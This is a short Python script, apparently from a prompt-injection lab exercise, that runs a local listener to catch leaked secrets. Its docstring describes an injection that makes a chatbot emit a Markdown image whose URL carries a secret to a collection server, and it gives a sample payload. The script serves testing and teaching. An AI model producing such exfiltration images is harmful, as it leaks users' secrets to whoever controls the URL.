"""
Tiny local listener for the data-exfiltration test (Activity 1).

If an injection makes the bot emit a Markdown image like
    ![x](http://127.0.0.1:9999/leak?d=<secret>)
the browser fetches it when rendering, and the secret lands here in the query string.

Run:  python exfil_listener.py   (listens on 127.0.0.1:9999, prints every hit)
"""
from http.server import BaseHTTPRequestHandler, HTTPServer
from datetime import datetime

# 1x1 transparent GIF so the browser gets a valid image back.
PIXEL = bytes.fromhex(
    "47494638396101000100800000ffffff00000021f90401000000002c00000000010001000002024401003b"
)


class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        print(f"[{datetime.now():%H:%M:%S}] EXFIL  {self.path}   (from {self.client_address[0]})")
        self.send_response(200)
        self.send_header("Content-Type", "image/gif")
        self.end_headers()
        self.wfile.write(PIXEL)

    def log_message(self, *args):
        pass  # silence default noisy logging


if __name__ == "__main__":
    print("[exfil_listener] listening on http://127.0.0.1:9999  — waiting for leaks…")
    HTTPServer(("127.0.0.1", 9999), Handler).serve_forever()
